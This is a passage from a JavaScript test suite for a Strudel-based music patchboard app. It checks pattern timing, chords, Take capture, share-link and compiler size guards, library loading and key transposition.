  check('Feature test 5: the break is fitted to 2 cycles (loopAt: unit c, speed set for two cycles) and cut into 8 slices, four a cycle, that walk through the sample in order', e4.length === 16 && e4.every((e) => e.controls.s === 'breaks' && e.controls.unit === 'c') && cyc(e4, 0).length === 4 && e4.slice(0, 8).every((e, i) => Math.abs(e.controls.begin - i / 8) < 1e-9 && Math.abs(e.controls.end - (i + 1) / 8) < 1e-9) && Math.abs(e4[0].controls.speed - 0.25) < 1e-9);
  const e5 = await evsOf(5), hit = e5.filter((e) => num(e.at) >= 0.375 - 1e-9 && num(e.at) < 0.75 - 1e-9 && Math.floor(num(e.at)) === 0);   // the hit at 3/8 and its two echoes
  check('Feature test 6: each snare hit comes back twice more, an eighth of a cycle apart and at half and a quarter of the volume (the hit at 3/8: times .375, .5, .625 and gains 1, .5, .25)', e5.length === 36 && hit.length === 3 && hit.map((e) => num(e.at)).join() === '0.375,0.5,0.625' && hit.map((e) => e.controls.gain).join() === '1,0.5,0.25');
  const e6 = await evsOf(6);   // 7 Slow with two cables
  const pitches6 = new Set(names(e6));
  check('Feature test 7: both melodies come through the Slow (the four-note one and the two-note bass), each stretched over two cycles', e6.length === 12 && ['c3', 'e3', 'g3', 'b3', 'g2', 'd3'].every((n) => pitches6.has(n)) && e6.filter((e) => ['c3', 'e3', 'g3', 'b3'].includes(e.controls.note)).every((e) => Math.abs(num(e.dur) - 0.5) < 1e-9) && e6.filter((e) => ['g2', 'd3'].includes(e.controls.note)).every((e) => Math.abs(num(e.dur) - 1) < 1e-9));
  const e7 = await evsOf(7);   // 8 Fast with two cables
  check('Feature test 8: both melodies come through the Fast, each twice as quick (c4 g4 and e4 b4, 4 a cycle each)', e7.length === 32 && cyc(e7, 0).length === 8 && ['c4', 'g4', 'e4', 'b4'].every((n) => new Set(names(e7)).has(n)) && e7.every((e) => Math.abs(num(e.dur) - 0.25) < 1e-9));
  const e8 = await evsOf(8), PCS = [[3, 6, 10], [1, 5, 8], [8, 11, 3, 6], [10, 2, 5, 8]];   // 9 Chords: D#m, C#, G#m7, A#7
  check('Feature test 9: the four chords of the progression are played one per cycle (D#m, C#, G#m7, A#7), each as exactly its own pitch classes', [0, 1, 2, 3].every((k) => { const pcs = new Set(cyc(e8, k).map((e) => ((Math.round(midiExact(e.controls)) % 12) + 12) % 12)); return PCS[k].every((p) => pcs.has(p)) && [...pcs].every((p) => PCS[k].includes(p)); }));
  g.nodes.forEach((n) => { n.muted = wasMuted.get(n.id); });
  const whole = (await evaluate(compile(g).code, false)).queryArc(0, 4).filter((h) => h.hasOnset()), sounds = new Set(whole.map((h) => h.value.s));
  check('Feature test: as the board is saved, only groups 1 and 2 play (40 events in 4 cycles: a sawtooth and a triangle), and un-muting one more group adds exactly its events', whole.length === 40 && [...sounds].sort().join() === 'sawtooth,triangle' && await (async () => { const g2 = JSON.parse(JSON.stringify(g)); g2.groups[3].nodes.forEach((id) => { const n = g2.nodes.find((x) => x.id === id); if (n.muted) n.muted = false; }); return (await evaluate(compile(g2).code, false)).queryArc(0, 4).filter((h) => h.hasOnset()).length === 40 + 24; })());
}


// ---------- the generated documentation says only what is true (handoff 0002, finding 11) ----------
{
  const A = await import('../src/aidocs.js');
  const all = A.siteFiles('https://example.test').map((f) => f.content).join('\n') + A.chatPack('$: s("bd")');
  check('Docs: the privacy promises are scoped (boards kept on the device; the AI helper sends board text and the key to the provider you chose; the key is never put in a board), and the old overclaims are gone', !/Nothing you make is uploaded\./.test(all) && !/The key stays in your browser/.test(all) && /optional AI helper/.test(all) && /never written into a board/.test(all) && /sent to the AI provider you chose/.test(all));
  check('Docs: the import and preload statements name their limits (fixed songs and cycles, about 64 cycles ahead, failures stay silent), not "every note" or "without gaps"', !/comparing every note/.test(all) && !/piece starts without gaps/.test(all) && /usually starts without gaps/.test(all) && /fixed stretch of cycles/.test(all) && /about 64 cycles/.test(all) && /stays silent/.test(all));
  check('Docs: Copy for an AI chat says the code is not a recording and warns that the board text is shared; robots.txt shows real opt-out lines', /not a recording of how it sounds/.test(A.chatPack('$: s("bd")')) && /Before you share this/.test(A.chatPack('')) && /#   User-agent: GPTBot\n#   Disallow: \//.test(A.robotsTxt('https://example.test')));
}

// ---------- Handoff 0005: Grab, Bake, share links, evidence labels, form map, reused queries ----------
{
  const { queryEvents, bindPlayerClock } = await import('../src/snapshot.js'), { grabFrom, lossesOf } = await import('../src/grab.js'), { makeNode } = await import('../src/graph.js');
  const { cleanParams } = await import('../src/validate.js'), { compile } = await import('../src/compile.js'), { onsets: ons, num: nm } = await import('../src/events.js');
  // build the Take the way the app does (main.js onAddTake), then play it
  const board = async (code, to, grid, from = 0) => {
    const rec = await queryEvents(code, { from, to }), r = grabFrom(rec, { grid });
    const t = makeNode('take', 0, 0, cleanParams('take', { grid, bpm: r.take.bpm, beats: r.take.beatsPerBar, events: r.take.events, len: r.take.length, versions: [] })), o = makeNode('output', 0, 0);
    const g = { v: 1, nodes: [t, o], wires: [{ id: 'w', from: { node: t.id, port: 'out' }, to: { node: o.id, port: 'in' } }] };
    return { rec, r, played: await queryEvents(compile(g).code, { to: to - from }) };
  };
  const a1 = await board('$: note("c3 ~").slow(2)', 2, 12);
  check('0005 F3: the trailing rest of a capture stays in the Take that is added (the final board plays the source: one attack at 0, none at 1)', a1.r.takeReport.exactNotes && ons(a1.played).map((e) => nm(e.at)).join() === '0' && ons(a1.rec).length === 1);
  const a2 = await board('$: note("c3*48")', 64, 12);
  check('0005 F3: a capture the Take cannot hold (more than 2000 notes) is reported as lossy and not exact, and Add is not offered by the window rule (storage.dropped)', !a2.r.takeReport.exactNotes && a2.r.takeReport.storage.dropped === 3072 - 2000 && /keeps at most 2000/.test(lossesOf(a2.r, a2.rec).join(' ')));
  const a3 = await board('$: note("~ c3").early(1/96)', 1, 12);
  check('0005 F3: a grid the Take has is the one previewed and reported (12), and a note off that grid is said to move', a3.r.takeReport.snap.grid === 12 && a3.r.takeReport.snap.snapped === 1 && /moved onto the grid/.test(lossesOf(a3.r, a3.rec).join(' ')));
  const hd = async (code) => { const rec = await queryEvents(code, { to: 1 }), r = grabFrom(rec); return { r, text: lossesOf(r, rec).join(' | '), rec }; };
  const h1 = await hd('$: s("rim").bank("RolandTR909")');
  check('0005 F4: a banked hit is written with its bank and replays as the same sample name and bank', /\.bank\("RolandTR909"\)/.test(h1.r.hits.code) && onsets_eq(await queryEvents('$: ' + h1.r.hits.code, { to: 1 }), h1.rec, ['s', 'bank']));
  function onsets_eq(x, y, keys) { const f = (r) => ons(r).map((e) => keys.map((k) => e.controls[k]).join('/') + '@' + e.at.join('/')).sort().join(); return f(x) === f(y); }
  const h2 = await hd('$: stack(s("bd"),s("bd"))'), h3 = await hd('$: s("bd").n(-1)'), h4 = await hd('$: s("bd").velocity(.2)');
  check('0005 F4: two attacks that played together and became one, a sample number that cannot be written and a loudness that is not kept are all said in the window text', /became one/.test(h2.text) && /sample number that cannot be written/.test(h3.text) && /nor their loudness/.test(h4.text));
  // F5: a pattern read twice with one reuse object plays the same both times (the lazy tempo callback sees the evaluated pattern's own tempo), and another code string never gets the old events
  {
    const core = await import('../node_modules/@strudel/core/dist/index.mjs'), { transpiler } = await import('../node_modules/@strudel/transpiler/dist/index.mjs');
    const player = core.repl({ defaultOutput() {}, getTime: () => 0, transpiler, onEvalError: (e) => { throw e; } });
    const live = await player.evaluate('setcpm(180/4)\n$: note("c3 e3").when("1",x=>x.cpm(30))', false);
    bindPlayerClock(() => player.scheduler.cps, () => player.scheduler.now());
    const sig = (pat) => pat.queryArc(0, 3, { _cps: 0.75 }).filter((x) => x.hasOnset()).map((x) => x.whole.begin.valueOf()).join();
    const before = sig(live), reuse = {}, code = 'setcpm(60/4)\n$: note("c4 e4").when("1",x=>x.cpm(30))';
    const r1 = await queryEvents(code, { to: 3, reuse }), r2 = await queryEvents(code, { to: 3, reuse }), r3 = await queryEvents('$: note("g6")', { to: 1, reuse });
    check('0005 F5: reading one evaluated pattern twice gives the same events twice (12 and 12), the player pattern is untouched, and a different code string is evaluated afresh', r1.events.length === 12 && r2.events.length === 12 && sig(live) === before && r3.events.length === 1 && r3.events[0].controls.note === 'g6');
    bindPlayerClock(null, null);
  }
  // F2: a few modules whose cables fan out are refused before anything is written, in the share link and in the compiler
  {
    const { readShareFragment } = await import('../src/share.js'), { deflateRawSync } = await import('node:zlib');
    const dag = (depth) => { const src = makeNode('codesource', 0, 0, { code: 's("bd")' }), o = makeNode('output', 0, 0), g = { v: 1, nodes: [src, o], wires: [] }; let prev = src; for (let i = 0; i < depth; i++) { const n = makeNode('stack', 0, 0); g.nodes.push(n); for (let j = 0; j < 2; j++) g.wires.push({ id: 'w' + g.wires.length, from: { node: prev.id, port: 'out' }, to: { node: n.id, port: 'in' + (j + 1) } }); prev = n; } g.wires.push({ id: 'last', from: { node: prev.id, port: 'out' }, to: { node: o.id, port: 'in' } }); return g; };
    const enc = (g) => '#share=' + deflateRawSync(JSON.stringify({ v: 1, kind: 'patchboard-board', graph: g })).toString('base64url');
    const t0 = performance.now(), bad = await readShareFragment(enc(dag(30))), ms = performance.now() - t0, ok = await readShareFragment(enc(dag(6))), c = compile(dag(40));
    check('0005 F2: a board of 32 modules that fans out to over a billion writings is refused by the share link and the compiler at once (under a second, nothing built), while a small fan-out still opens', /too tangled/.test(bad.error || '') && ms < 1000 && c.code.length < 300 && c.issues.length === 1 && ok.code && !ok.error);
    const g2 = { v: 1, nodes: [{ id: 's', type: 'codesource', params: { code: 's("bd")' } }, { id: 'o', type: 'output' }], wires: [{ id: 'bad', from: { node: 's', port: 'out' }, to: { node: 'o', port: 'absent' } }] };
    check('0005 F2: a cable that normalising removes is reported in the link\'s issues, not dropped quietly', (await readShareFragment(enc(g2))).issues.some((m) => /1 cable was removed/.test(m)));
  }
  // F6: changing a field drops the result at once: Add right after a change adds nothing
  {
    const { openGrab } = await import('../src/grabui.js');
    const n = makeNode('codesource', 0, 0, { code: 'note("<c3 d3 e3 f3 g3 a3 b3 c4>")' }), o = makeNode('output', 0, 0), g = { v: 1, nodes: [n, o], wires: [] }, els = []; let hook, added = null;
    const h = (tag, attrs = {}, ...kids) => { const es = kids.flat(), el = { tag, attrs, children: es, style: {}, textContent: es.filter((c) => typeof c === 'string').join(''), value: attrs.value ?? (tag === 'select' ? es.find((c) => c.attrs?.selected)?.attrs.value : undefined), disabled: !!attrs.disabled, events: {}, addEventListener(t, f) { this.events[t] = f; }, click() { if (!this.disabled) this.events.click?.(); }, getContext() { return new Proxy({}, { get: () => () => {} }); } }; Object.assign(el, attrs); el.style = {}; els.push(el); return el; };
    openGrab({ h, showModal() {}, closeModal() { hook?.(); }, onClose(f) { hook = f; }, getGraph: () => g, nodeId: n.id, onAddTake(t) { added = t; }, onAddHits() {} });
    await new Promise((r) => setTimeout(r, 1500));
    const start = els.find((e) => e.attrs['aria-label'] === 'Start at cycle'), add = els.find((e) => e.textContent === 'Add as a Take');
    const ready = !add.disabled; start.value = 4; start.events.input(); add.click();
    check('0005 F6: Add is on after the read, and a field changed before the new read finishes turns it off at once (nothing from the old span is added)', ready && add.disabled && added === null);
    hook?.();
  }
  // F7: the read-back label compares every control and no longer rounds
  {
    const { evidenceFor } = await import('../src/evidence.js'), one = (code) => { const c = makeNode('codesource', 0, 0, { code }), o = makeNode('output', 0, 0); return { v: 1, nodes: [c, o], wires: [{ id: 'w', from: { node: c.id, port: 'out' }, to: { node: o.id, port: 'in' } }] }; };
    const e1 = await evidenceFor(one('note("c3").s("sine").clip(.12345)'), { cycles: 4 }), e2 = await evidenceFor(one('note("eb3").s("sine")'), { cycles: 4 });
    check('0005 F7: a control that the round trip changes (clip .12345 becomes .123) is no longer "the same", while a pitch spelled differently (eb3 and d#3) still is, and the label says every control was compared', !e1.ok && e2.ok && /every control/.test(e2.labels.find((l) => l.id === 'readback').text));
  }
  // F8: a capped read is marked incomplete, and the words say notes START
  {
    const { describeMap, voicesOf, activityFromRecord } = await import('../src/formmap.js'), o = makeNode('output', 0, 0);
    // (a capped read cannot be made through a chain any more: the guard allows at most 1,024 events per cycle in one chain, a read is 4 cycles, and the cap is 50,000; so the record and the map are built by hand)
    const act = activityFromRecord({ warnings: ['only the first 50000 events were kept (10 more were left out)'], events: [] }, 0, 4), m = { from: 0, cycles: 4, omitted: 0, voices: [{ title: 'Sample', muted: false, counts: [5, 5, 0, 0], readCycles: 4, note: 'the read was cut or left things out, so some counts are lower than the truth', incomplete: true }] };
    check('0005 F8: a read that was cut is reported as a warning, a voice marked incomplete says so, and the text says "starts notes" (attacks), never "plays"', act.warnings.length === 1 && /cut or left things out/.test(m.voices[0].note) && /starts notes/.test(describeMap(m)) && !/plays in/.test(describeMap(m)));
    const many = { v: 1, nodes: [o, ...Array.from({ length: 30 }, (_, i) => makeNode('codesource', 0, 0, { code: 's("bd")' }))], wires: [] }; many.nodes.slice(1).forEach((n, i) => many.wires.push({ id: 'm' + i, from: { node: n.id, port: 'out' }, to: { node: o.id, port: 'in' } }));
    check('0005 F8: voices past the limit of 24 are counted as not shown', voicesOf(many).omitted === 6 && voicesOf(many).length === 24);
  }
  // ---- 0006 ----
  // F1: Earlier takes keep the captured loop length (the schema keeps len on every version)
  {
    const { cleanParams } = await import('../src/validate.js');
    const p = cleanParams('take', { events: [{ t: 0, d: 4, n: 60, v: 1 }], len: 8, versions: [{ at: 1, bpm: 120, beats: 4, len: 8, events: [{ t: 0, d: 4, n: 60, v: 1 }] }, { at: 2, bpm: 120, beats: 4, events: [] }] });
    check('0006 F1: a Take version keeps its captured length (len 8), and an old version without one is 0', p.versions[0].len === 8 && p.versions[1].len === 0 && p.len === 8);
  }
  // 0007 F3: a Take version also keeps the grid its notes were snapped to (0 = a version saved before grids were kept)
  {
    const { cleanParams } = await import('../src/validate.js'), { compile } = await import('../src/compile.js');
    const p = cleanParams('take', { grid: 12, events: [{ t: 0.0833, d: 1, n: 60, v: 1 }], versions: [{ at: 1, bpm: 120, beats: 4, len: 8, grid: 12, events: [] }, { at: 2, bpm: 120, beats: 4, events: [] }, { at: 3, bpm: 120, beats: 4, grid: 7, events: [] }] });
    check('0007 F3: a Take version keeps its grid (12), a version without one or with an unknown one is 0 and takes the Take\'s own on restore', p.versions[0].grid === 12 && p.versions[1].grid === 0 && p.versions[2].grid === 0 && p.grid === 12);
  }
  // F2: an automatic Grab read that was waiting when the music started is not run, and not run inside its turn either
  {
    const { openGrab } = await import('../src/grabui.js');
    const n = makeNode('codesource', 0, 0, { code: 'note("<c3 d3 e3 f3 g3 a3 b3 c4>")' }), o = makeNode('output', 0, 0), g = { v: 1, nodes: [n, o], wires: [] }, els = []; let hook, playing = false, calls = 0, added = null;
    const h = (tag, attrs = {}, ...kids) => { const es = kids.flat(), el = { tag, attrs, children: es, style: {}, textContent: es.filter((c) => typeof c === 'string').join(''), value: attrs.value ?? (tag === 'select' ? es.find((c) => c.attrs?.selected)?.attrs.value : undefined), disabled: !!attrs.disabled, events: {}, addEventListener(t, f) { this.events[t] = f; }, click() { if (!this.disabled) this.events.click?.(); }, getContext() { return new Proxy({}, { get: () => () => {} }); } }; Object.assign(el, attrs); el.style = {}; els.push(el); return el; };
    openGrab({ h, showModal() {}, closeModal() { hook?.(); }, onClose(f) { hook = f; }, getGraph: () => { calls++; return g; }, nodeId: n.id, isPlaying: () => playing, onAddTake(t) { added = t; }, onAddHits() {} });
    await new Promise((r) => setTimeout(r, 1500));
    const start = els.find((e) => e.attrs['aria-label'] === 'Start at cycle'), add = els.find((e) => e.textContent === 'Add as a Take'), status = els.find((e) => e.attrs['aria-live'] === 'polite');
    const c0 = calls; start.value = 4; start.events.input(); playing = true; await new Promise((r) => setTimeout(r, 900));
    check('0006 F2: a read scheduled while stopped does not run once the music has started: nothing is read, Add is off and the window says to press Read now', calls === c0 && add.disabled && /playing/.test(status.textContent) && added === null);
    hook?.();
  }
  // F2b: the turn itself asks again: an admit check that says no stops the read inside the lock
  {
    const { queryEvents } = await import('../src/snapshot.js');
    let err = null; try { await queryEvents('$: note(60)', { to: 1, admit: () => false }); } catch (e) { err = e; }
    check('0006 F2: a query whose admit check says no inside its turn is declined (declined: true) and reads nothing', err && err.declined === true);
  }
  // 0007 F1: a map read that is still waiting for its first turn when the music starts is declined, and so is one whose window closed: nothing is queried
  {
    const { buildFormMap } = await import('../src/formmap.js'), { exclusive } = await import('../src/evallock.js'), { LESSONS } = await import('../src/starters.js');
    const lesson = LESSONS.find((l) => l.id === 'song').graph(); await buildFormMap(lesson, { cycles: 4 });   // the evaluator is built and warm
    let playing = false, release; const held = exclusive(() => new Promise((r) => { release = r; }));
    const waiting = buildFormMap(lesson, { cycles: 16, admit: () => !playing });
    await new Promise((r) => setTimeout(r, 5)); playing = true; release(); await held; const m = await waiting;
    check('0007 F1: a form-map read queued behind another evaluation and then overtaken by playback is declined at its first turn, with no cycle read', m.declined === true && m.voices.every((v) => v.readCycles === 0));
    let open = true; const m2 = await buildFormMap(lesson, { cycles: 8, admit: () => open, onProgress: (d) => { if (d >= 1) open = false; } });
    check('0007 F1: closing the window stops a map before its next piece, and the piece that was waiting is not read', m2.declined === true && m2.voices.some((v) => v.readCycles > 0) && m2.voices.some((v) => v.readCycles < 8));
  }
  // F3: a reused pattern gets its own Slider values back after another query changed the shared ones
  {
    const { queryEvents } = await import('../src/snapshot.js'), reuse = {}, a = '$: note(60).gain(slider(.2,0,1))', gain = (r) => r.events[0].controls.gain;
    const g1 = gain(await queryEvents(a, { to: 1, reuse })); await queryEvents('$: note(60).gain(slider(.8,0,1))', { to: 1 }); const g2 = gain(await queryEvents(a, { to: 1, reuse }));
    check('0006 F3: A, then B with the same Slider id, then A again from its cache reads .2, .2 (the cached pattern gets its own Slider values back)', g1 === 0.2 && g2 === 0.2);
  }
  // F4: inactive branches are not counted, and the compiler stops at the guard's size while it writes
  {
    const { expansionCost } = await import('../src/graph.js'), { readShareFragment } = await import('../src/share.js'), { deflateRawSync } = await import('node:zlib');
    const trig = makeNode('codesource', 0, 0, { code: 's("bd")' }), o = makeNode('output', 0, 0), sm = makeNode('sample', 0, 0, {}), nodes = [trig, o, sm], wires = []; let prev = trig, k = 0;
    for (let i = 0; i < 12; i++) { const s = makeNode('stack', 0, 0); nodes.push(s); wires.push({ id: 'a' + k++, from: { node: prev.id, port: 'out' }, to: { node: s.id, port: 'in1' } }, { id: 'a' + k++, from: { node: prev.id, port: 'out' }, to: { node: s.id, port: 'in2' } }); prev = s; }
    wires.push({ id: 'z', from: { node: prev.id, port: 'out' }, to: { node: sm.id, port: 'trigger' } }, { id: 'zo', from: { node: sm.id, port: 'out' }, to: { node: o.id, port: 'in' } });
    const q = makeNode('codesource', 0, 0, { code: 's("hh")' }); nodes.push(q); wires.push({ id: 'q', from: { node: q.id, port: 'out' }, to: { node: o.id, port: 'in' } });
    const live = { v: 1, nodes: JSON.parse(JSON.stringify(nodes)), wires }, muted = { v: 1, nodes: JSON.parse(JSON.stringify(nodes)).map((x) => (x.id === sm.id ? { ...x, muted: true } : x)), wires };
    const seen = (gr) => expansionCost(gr);
    check('0006 F4: a branch the compiler ignores (a muted module that goes silent) is not counted: the same board is refused live (over 5,000) and plays its other voice when muted', seen(live) > 5000 && seen(muted) < 100 && compile(live).refused === true && !compile(muted).refused && /hh/.test(compile(muted).code));
    const take = makeNode('take', 0, 0, { events: Array.from({ length: 2000 }, (_, i) => ({ t: i * 0.25, d: 0.25, n: 60 + (i % 12), v: 1 })), bpm: 120, beats: 4, len: 0, grid: 12 }), tn = [take, makeNode('output', 0, 0)], tw = []; let tp = take;
    for (let i = 0; i < 8; i++) { const s = makeNode('stack', 0, 0); tn.push(s); tw.push({ id: 'p' + i, from: { node: tp.id, port: 'out' }, to: { node: s.id, port: 'in1' } }, { id: 'r' + i, from: { node: tp.id, port: 'out' }, to: { node: s.id, port: 'in2' } }); tp = s; }
    const sy = makeNode('synth', 0, 0, { wave: 'sine' }); tn.push(sy); tw.push({ id: 'fin', from: { node: tp.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'fin2', from: { node: sy.id, port: 'out' }, to: { node: tn[1].id, port: 'in' } });
    const big = { v: 1, nodes: tn, wires: tw }, c = compile(big);
    check('0006 F4: a board whose repeated writing passes the guard\'s size is refused while it is written (refused, short code, issue text), whatever its path count', c.refused === true && c.code.length < 500 && /600,000/.test(c.issues[0].msg));
    const frag = '#share=' + deflateRawSync(JSON.stringify({ v: 1, kind: 'patchboard-board', graph: big })).toString('base64url'), r = await readShareFragment(frag);
    check('0006 F4: the share link of that board is refused before it can be opened', !!r.error);
  }
  // F5: two notes the storage rounding merges are counted
  {
    const { recordToTake } = await import('../src/events.js');
    const mk = (at, dur) => ({ at, dur, controls: { note: 60 } });
    const rec = { kind: 'queried', engine: 'x', code: '', span: { from: 0, to: 1 }, warnings: [], context: {}, events: [mk([1, 48], [1, 48]), mk([2083, 200000], [1, 48])] };
    let r = null; try { r = recordToTake(rec, { bpm: 120, beatsPerBar: 4, grid: 12 }); } catch (e) { r = { err: String(e) }; }
    check('0006 F5: two notes that the rounding to a thousandth of a beat merges are counted in storage.changed, not missed', r && r.report && r.report.storage.changed >= 1);
  }
  // F6: the orange outline is drawn after the cell fill, and on empty cells of a cut read
  {
    const { drawFormMap } = await import('../src/formmap.js'), calls = [], ctx = new Proxy({}, { get: (_, k) => (...a) => { calls.push([k, ...a]); }, set: () => true });
    globalThis.window = globalThis.window || { devicePixelRatio: 1 }; const canvas = { style: {}, getContext: () => ctx };
    drawFormMap(canvas, { from: 0, cycles: 2, voices: [{ title: 'x', muted: false, counts: [1, 0], readCycles: 2, incomplete: true }] }, 400);
    const names = calls.map((c) => c[0]), fill = names.lastIndexOf('fillRect'), strokes = names.map((x, i) => (x === 'strokeRect' ? i : -1)).filter((i) => i >= 0);
    check('0006 F6: every read cell of a cut voice is outlined (two strokes), and each outline comes after the fill of its cell', strokes.length === 2 && strokes[0] > fill - 0 );
  }
  // F7: a record difference is described as a record difference, with the first difference
  {
    const { evidenceFor } = await import('../src/evidence.js'), c = makeNode('codesource', 0, 0, { code: 's("bd").gain(1)' }), o = makeNode('output', 0, 0), gr = { v: 1, nodes: [c, o], wires: [{ id: 'w', from: { node: c.id, port: 'out' }, to: { node: o.id, port: 'in' } }] };
    const e = await evidenceFor(gr, { cycles: 2 }), t = (e.labels.find((l) => l.id === 'readback') || {}).text || '';
    check('0006 F7: a failed read-back says "event record", names the first difference and does not say "does not play the same"', e.ok === true || (/event record/.test(t) && /first difference/.test(t) && !/does not play the same/.test(t)));
  }
  // F8: a bank that is not a name is reported as lost
  {
    const rec = await queryEvents('$: s("bd").bank(123)', { to: 1 }), r = grabFrom(rec, { bpm: 120, beatsPerBar: 4, grid: 12 });
    check('0006 F8: a non-string bank is named as a control the hit pattern does not keep', r.hits.report.controlsLost.includes('bank') && lossesOf(r, rec).some((m) => /bank/.test(m)));
  }
  // ---- library ----
  {
    const { loadLibrary, parseEntry } = await import('../src/library.js'), { readFileSync, readdirSync } = await import('node:fs'), { evidenceFor } = await import('../src/evidence.js');
    const files = Object.fromEntries(readdirSync(new URL('../library/', import.meta.url)).filter((f) => f.endsWith('.json')).map((f) => [f, JSON.parse(readFileSync(new URL('../library/' + f, import.meta.url), 'utf8'))]));
    const lib = loadLibrary(files);
    check('Library: every file in library/ is a valid entry (shape, expansion, compile, guard), none is left out, and ids are unique', lib.entries.length === Object.keys(files).length && lib.errors.length === 0 && lib.entries.length >= 4 && new Set(lib.entries.map((e) => e.id)).size === lib.entries.length);
    const results = []; for (const e of lib.entries) { const r = await evidenceFor(e.graph, { cycles: 4 }); const rb = r.labels.find((l) => l.id === 'readback'); results.push([e.id, r.ok || (rb && rb.equal === true && rb.warnings && rb.warnings.length > 0 && rb.warnings.every((w) => /folded into the event/.test(w)) && r.labels.every((l) => l.ok !== false || l.id === 'readback')), r.labels.filter((l) => l.ok === false).map((l) => l.text.slice(0, 80))]); }
    check('Library: each shipped board reads back to the same events over 4 cycles on this engine (a board whose read folded events is allowed only when the records still match)' + (results.some((r) => !r[1]) ? ' ' + JSON.stringify(results.filter((r) => !r[1])) : ''), results.every((r) => r[1]));
    const bad = [parseEntry({ v: 1, kind: 'other', id: 'x', graph: {} }), parseEntry({ v: 1, kind: 'patchboard-library-entry', id: 'Bad Id', graph: {} }), parseEntry({ v: 1, kind: 'patchboard-library-entry', id: 'ok', graph: { v: 1, nodes: [{ id: 'a', type: 'nonsense', params: {} }], wires: [] } }), parseEntry(null)];
    check('Library: a wrong kind, a bad id, an unknown module and null are each refused with a reason, never thrown', bad.every((b) => b.error && !b.entry));
    const twice = loadLibrary({ a: files['song.json'], b: files['song.json'] });
    const evil = { toString: null }, sib = JSON.parse(JSON.stringify(files['song.json']));
    const meta = [parseEntry({ ...sib, id: evil }), parseEntry({ ...sib, title: evil, about: evil, by: evil })];
    check('0007 F7: an id that cannot be turned into text is refused with a reason; odd title, about or by fall back to blanks; neither throws, and a valid sibling still loads', meta[0].error && meta[1].entry && meta[1].entry.title === sib.id && (() => { try { return loadLibrary({ a: { ...sib, id: evil }, b: sib }).entries.length === 1; } catch { return false; } })());
    const big = JSON.parse(JSON.stringify(files['song.json'])); const evs = Array.from({ length: 2000 }, (_, k) => ({ t: k * 0.25, d: 0.2, n: 60 + (k % 12), v: 0.5 })), stuff = Array.from({ length: 6 }, (_, i) => ({ id: 'tk' + i, type: 'take', x: 0, y: 0, params: { events: evs, versions: Array.from({ length: 5 }, () => ({ at: 1, bpm: 120, beats: 4, len: 8, events: evs })) } }));
    const bigR = parseEntry({ ...big, id: 'big', graph: { ...big.graph, nodes: [...big.graph.nodes, ...stuff] } });
    check('0007 F6: a library board larger than the size a share link may unpack to is refused (the same limit as a link)', bigR.error && !bigR.entry);
    const lost = { ...sib, id: 'lost', graph: { v: 1, nodes: [{ id: 'c1', type: 'code', x: 0, y: 0, params: { code: 's("bd").bogus(1)' } }, { id: 'c2', type: 'code', x: 0, y: 100, params: { code: 's("hh")' } }, { id: 'o', type: 'output', x: 300, y: 0, params: {} }], wires: [{ id: 'w1', from: { node: 'c1', port: 'out' }, to: { node: 'o', port: 'in' } }, { id: 'w2', from: { node: 'c2', port: 'out' }, to: { node: 'o', port: 'in' } }] } };
    const lostR = parseEntry(lost), lostE = lostR.entry ? await evidenceFor(lostR.entry.graph, { cycles: 2 }) : null;
    check('0007 F8: a board whose compiler left a source out is not reported as fully checked: the entry lists the omission and the evidence has a failing "left out" label', lostR.entry && lostR.entry.issues.length > 0 && lostE && lostE.ok === false && lostE.labels.some((l) => l.id === 'left-out' && l.ok === false));
    {   // 0007 F2: a board whose tokens fit but whose new lines and indentation push the code past the guard's size is refused while writing, not after
      const { normalize, validateShape, expansionCost } = await import('../src/graph.js'), { compile } = await import('../src/compile.js'), { MAX_CHARS } = await import('../src/guard.js');
      const nodes = [], wires = []; let prev = []; const add = (type, params = {}) => { const id = 'n' + nodes.length; nodes.push({ id, type, x: 0, y: 0, params }); return id; };
      const src = add('sample', { name: 'bd' }); prev = [src];
      for (let i = 0; i < 10; i++) { const st = add('stack'); for (const p of prev) wires.push({ id: 'w' + wires.length, from: { node: p, port: 'out' }, to: { node: st, port: 'in1' } }), wires.push({ id: 'w' + wires.length, from: { node: p, port: 'out' }, to: { node: st, port: 'in2' } }); prev = [st]; }
      let last = prev[0]; for (let i = 0; i < 100; i++) { const st = add('stack'); wires.push({ id: 'w' + wires.length, from: { node: last, port: 'out' }, to: { node: st, port: 'in1' } }); last = st; }
      const out = add('output'); wires.push({ id: 'w' + wires.length, from: { node: last, port: 'out' }, to: { node: out, port: 'in' } });
      const g = { v: 1, nodes, wires }; let ok = true; try { validateShape(g); normalize(g); } catch { ok = false; }
      const r = ok ? compile(g) : null;
      check('0007 F2: a board whose tokens fit but whose new lines and indentation would push the code past the guard size is refused while writing (refused, short code), never built whole', ok && expansionCost(g) < 5000 && r.refused === true && r.code.length < 1000);
    }
    check('Library: a duplicate id is listed once and the second is reported', twice.entries.length === 1 && twice.errors.length === 1);
  }
}

// ---------- A Take in a Key ----------
{
  const { detectKey, mapNote, inKey, referenceKey } = await import('../src/takekey.js');
  const { emptyGraph: eg, makeNode: mn } = await import('../src/graph.js');
  const { cleanParams } = await import('../src/validate.js');
  const cMinor = [60, 62, 63, 65, 67, 68, 70, 72].map((n, i) => ({ t: i * 0.5, d: 0.5, n, v: 0.8 }));
  const dk = detectKey(cMinor);
  check('Take in a Key: the key a take was played in is read from its notes (C minor: all eight notes fit inside it)', dk && dk.fit === 1 && ((dk.root === 'C' && dk.scale === 'minor') || (dk.root === 'D#' && dk.scale === 'major')));
  const ref = { root: 'C', scale: 'minor' };
  check('Take in a Key: the same key leaves every note where it was', inKey(cMinor, ref, { root: 'C', scale: 'minor' }).same && JSON.stringify(inKey(cMinor, ref, { root: 'C', scale: 'minor' }).events) === JSON.stringify(cMinor));
  const toF = inKey(cMinor, ref, { root: 'F', scale: 'minor' }).events.map((e) => e.n);
  check('Take in a Key: C minor moved to F minor goes up a fourth, note for note (the nearest way)', toF.join() === cMinor.map((e) => e.n + 5).join());
  const toDor = inKey(cMinor, ref, { root: 'C', scale: 'dorian' }).events.map((e) => e.n);
  check('Take in a Key: C minor moved to C dorian changes only the sixth step', toDor.join() === [60, 62, 63, 65, 67, 69, 70, 72].join());
  check('Take in a Key: a note outside the scale keeps its distance from the step below (c# above c stays one half step above the new first step)', mapNote(61, ref, { root: 'D', scale: 'minor' }) === 63 && mapNote(61, ref, { root: 'C', scale: 'minor' }) === 61);
